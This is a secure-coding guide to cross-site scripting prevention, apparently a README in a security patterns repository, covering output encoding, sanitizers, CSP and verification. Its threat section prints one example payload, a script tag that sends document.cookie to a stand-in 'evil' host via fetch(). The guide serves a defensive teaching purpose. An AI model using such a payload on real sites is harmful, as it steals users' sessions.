# Pattern: Cross-Site Scripting (XSS) Prevention

> Part of **saltycodestudio-fort**. Read the repo
> [`PRINCIPLES.md`](../../PRINCIPLES.md) first — this pattern is one application
> of *defense-in-depth*, *secure-by-default*, *validate at trust boundaries*,
> *never trust client input*, and *deny-by-default*.
>
> **No control here makes you "unhackable."** Contextual output encoding is the
> single most effective control against XSS; combined with framework
> auto-escaping, allow-list HTML sanitization, and a strict CSP backstop, it
> raises the bar dramatically. These are necessary, not sufficient. Keep
> auditing, scanning, and pentesting. See also the companion pattern
> [`secure-headers-csp`](../secure-headers-csp/).

---

## The threat

**Cross-Site Scripting (XSS)** happens when untrusted input ends up in a page
in a way that the browser interprets as *code* (markup, script, an event
handler, a `javascript:` URL) instead of *inert data*. The attacker's script
then runs **in your origin, with your user's session** — the same trust the
user has.

The root cause is always the same mistake: **placing untrusted data into an
output context without encoding it for that exact context.** The browser's HTML
parser cannot tell which characters the developer meant as structure and which
arrived from an attacker, so it acts on all of them.

```text
# A profile page that interpolates a display name into HTML (NEVER do this):
"<h1>Welcome, " + displayName + "!</h1>"

# Attacker sets displayName to:  <script>fetch('//evil/x?c='+document.cookie)</script>
# Resulting markup:
<h1>Welcome, <script>fetch('//evil/x?c='+document.cookie)</script>!</h1>
#             ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
#             the browser parses and EXECUTES this in your origin
```

### The three flavors

- **Reflected XSS** — payload arrives in the request (query string, form field,
  header) and is echoed straight back in the response. One crafted link is
  enough.
- **Stored XSS** — payload is persisted (comment, profile field, filename) and
  served to *other* users later. The most damaging variety: one write, many
  victims, including admins.
- **DOM-based XSS** — the unsafe assembly happens entirely in client-side
  JavaScript (`innerHTML`, `document.write`, `eval`, `location` sinks,
  `dangerouslySetInnerHTML`). The server never sees the payload, so server-side
  encoding alone does not stop it. (OWASP **DOM-based XSS Prevention** cheat
  sheet.)

This maps to **OWASP Top 10 2021 A03: Injection** (XSS was merged into
Injection in 2021).

## Why it matters

A single injected `<script>` running in your origin can: read the DOM, steal
session tokens and CSRF tokens not protected by `HttpOnly`/SameSite, perform any
action the user can (transfer funds, change email, escalate), keylog, and
phish for credentials with a pixel-perfect fake form. Because the script runs as
the user, your *server-side* authorization checks all pass — the request is
"legitimate." XSS is consistently among the most common and most exploited web
vulnerabilities precisely because the attack surface (every place data reaches
the page) is enormous.

## The secure approach (defense-in-depth, secure-by-default, deny-by-default)

XSS prevention is a *layered* discipline. No single layer is trusted alone.

1. **Contextual output encoding — the primary control.** Encode untrusted data
   for the *specific* context it lands in. The same string needs different
   encoding for HTML body text, an HTML attribute, a JS string literal, a URL
   parameter, or CSS. There is no universal "escape" — the context decides.
   (OWASP **XSS Prevention Cheat Sheet**, Rules 1–5.)
2. **Use the framework's auto-escaping and do not defeat it.** React (`{value}`
   in JSX), Jinja2 (autoescape on), Angular, Vue, etc. auto-escape by default.
   The vulnerabilities live in the *escape hatches*:
   `dangerouslySetInnerHTML`, `{% autoescape false %}` / the `|safe` filter,
   `v-html`, `bypassSecurityTrustHtml`. Treat every escape hatch as a code
   smell that needs review.
3. **Sanitize, never "clean," when you must render user-supplied HTML.** If a
   feature genuinely needs rich text (a comment editor, a CMS body), run it
   through a vetted, allow-list sanitizer — **DOMPurify** in the browser/Node,
   **nh3** (Rust/ammonia) in Python. Allow-list the tags/attributes you want and
   *drop everything else* (deny-by-default). Never write your own regex
   "sanitizer" — XSS filter evasion is a well-documented, losing game.
4. **Avoid `dangerouslySetInnerHTML` (and `innerHTML`, `document.write`,
   `eval`).** Prefer setting `.textContent` / rendering text nodes. If you must
   inject HTML, the value MUST come straight out of a sanitizer with no
   concatenation afterward.
5. **Validate at the trust boundary, but do not confuse validation with
   output safety.** Input validation (allow-list types/shapes, see
   [`input-validation`](../input-validation/)) reduces the attack surface, but
   **encoding at output is what actually stops XSS** — the same value may be
   safe in one context and dangerous in another, so safety is decided at render
   time.
6. **CSP as a backstop, not a fix.** A strict `Content-Security-Policy` (nonce +
   `strict-dynamic`, `object-src 'none'`, `base-uri 'none'`) means that even if
   an injection slips past encoding, the browser refuses to execute inline or
   foreign script. Pair with **Trusted Types** (`require-trusted-types-for
   'script'`) in supporting browsers to lock down DOM sinks. See
   [`secure-headers-csp`](../secure-headers-csp/).
7. **Set cookies `HttpOnly` + `Secure` + `SameSite`.** This does not prevent
   XSS, but it shrinks the blast radius: a stolen-cookie path is closed off so
   an injection cannot trivially exfiltrate the session.
8. **Fail closed.** If the sanitizer or its DOM dependency is unavailable, do
   not fall back to rendering raw HTML — refuse to render and surface an error.

## DO

- **DO** rely on framework auto-escaping for the default path (React `{x}`,
  Jinja2 autoescape) and keep it on everywhere (secure-by-default).
- **DO** choose the encoder by **output context**: HTML body, attribute, JS,
  URL, CSS each get their own encoding.
- **DO** sanitize user HTML with a maintained, allow-list library (DOMPurify /
  nh3) configured deny-by-default, and re-sanitize on *output*, not just input.
- **DO** prefer `.textContent` / text nodes over `innerHTML`.
- **DO** treat every `dangerouslySetInnerHTML` / `|safe` / `v-html` /
  `bypassSecurityTrust*` as requiring a documented justification and review.
- **DO** validate `href`/`src` URL schemes against an allow-list
  (`https:`, `mailto:`, relative) to kill `javascript:` and `data:text/html`.
- **DO** deploy a strict CSP with a per-response nonce as the backstop, and
  consider Trusted Types for DOM-sink enforcement.
- **DO** encode for JSON-in-HTML safely (escape `<`, `>`, `&`, U+2028/U+2029)
  when embedding server state into a `<script>`.

## DON'T

- **DON'T** build HTML by concatenating untrusted strings.
- **DON'T** pass unsanitized values to `dangerouslySetInnerHTML`, `innerHTML`,
  `outerHTML`, `document.write`, `insertAdjacentHTML`, or `eval`.
- **DON'T** disable Jinja2 autoescape or slap `|safe` on user data; don't use
  Vue `v-html` or Angular `bypassSecurityTrustHtml` on user data.
- **DON'T** write your own regex/blocklist "sanitizer" or "strip tags" — filter
  evasion will beat it.
- **DON'T** assume input validation alone prevents XSS; encoding happens at the
  output context.
- **DON'T** treat CSP as a substitute for encoding — it is a mitigation layer
  behind it.
- **DON'T** put untrusted data inside an inline event handler (`onclick="..."`)
  or a `<script>` block expecting HTML-encoding to save you; those are
  script contexts, not HTML contexts.
- **DON'T** allow `javascript:` / `data:` / `vbscript:` URLs in user-supplied
  links.

## Common mistakes

- **Right encoding, wrong context.** HTML-encoding a value that lands inside a
  JS string or a URL does not make it safe; each context needs its own encoder.
  This is the #1 cause of "but I escaped it!" bugs.
- **Sanitizing on input only.** Data can be mutated, re-encoded, or combined
  after storage. Sanitize/encode at *output*, treating the datastore as
  untrusted (never trust stored data either).
- **`DOMPurify` with a custom config that re-opens holes.** Adding
  `ALLOW_UNKNOWN_PROTOCOLS`, allowing `<style>`/`<svg>`/`mathML` carelessly, or
  permitting `on*` attributes defeats the point. Keep the allow-list minimal.
- **DOM-XSS via client routing.** Reading `location.hash` / query params and
  writing them into `innerHTML` in a SPA. Server encoding never runs here — use
  text nodes, framework binding, or sanitize client-side, and adopt Trusted
  Types.
- **`dangerouslySetInnerHTML={{ __html: userMarkdown }}`** where `userMarkdown`
  was rendered by a Markdown lib with HTML pass-through enabled. Markdown
  renderers can emit raw HTML — sanitize the *output* HTML.
- **Mutation XSS (mXSS).** Sanitized HTML that the browser re-parses
  differently after insertion. Mitigated by keeping DOMPurify up to date and
  sanitizing in the same parsing context you render in.
- **Trusting `Content-Type`.** Serving user content as `text/html` when it
  should be `text/plain`/`application/json`; always set correct types and
  `X-Content-Type-Options: nosniff` (see `secure-headers-csp`).

## Verification

- **Automated:** run a SAST/linter rule set — ESLint `react/no-danger`,
  `eslint-plugin-no-unsanitized`; Semgrep XSS rules; Bandit for Python. CI
  should fail on new `dangerouslySetInnerHTML` / `|safe` / `innerHTML` without
  an allow-list comment.
- **Dynamic:** fuzz every reflection/storage point with the OWASP XSS filter
  evasion payloads; confirm they render as inert text, not executable nodes.
- **CSP report-only:** ship the CSP in report-only first and watch for inline
  script violations — they often reveal an unencoded sink.
- **Cookie audit:** confirm session cookies are `HttpOnly; Secure; SameSite`.

## References (OWASP & standards)

- OWASP **Cross Site Scripting Prevention Cheat Sheet** —
  https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- OWASP **DOM-based XSS Prevention Cheat Sheet** —
  https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html
- OWASP **Content Security Policy Cheat Sheet** —
  https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html
- OWASP **XSS attack reference** — https://owasp.org/www-community/attacks/xss/
- **OWASP Top 10 2021 A03: Injection** — https://owasp.org/Top10/A03_2021-Injection/
- **OWASP ASVS** V5.3 (Output Encoding & Injection Prevention) —
  https://owasp.org/www-project-application-security-verification-standard/
- **DOMPurify** — https://github.com/cure53/DOMPurify
- **nh3** (Python binding for ammonia) — https://nh3.readthedocs.io/
- W3C **Trusted Types** — https://www.w3.org/TR/trusted-types/
- MDN **`Element.textContent`** vs `innerHTML` —
  https://developer.mozilla.org/en-US/docs/Web/API/Element/textContent

## Files

- `xss-prevention.ts` — Node/TypeScript. Contextual encoders, DOMPurify+jsdom
  server-side HTML sanitizer (deny-by-default allow-list), a safe React
  rendering helper that avoids `dangerouslySetInnerHTML`, URL-scheme allow-list,
  and a per-response CSP nonce backstop. Drop-in for Express; notes for
  Fastify/Next.js.
- `xss-prevention.py` — Python/FastAPI. `markupsafe` contextual escaping,
  autoescaped Jinja2 templates, `nh3` allow-list HTML sanitization, URL-scheme
  allow-list, and a CSP backstop header.
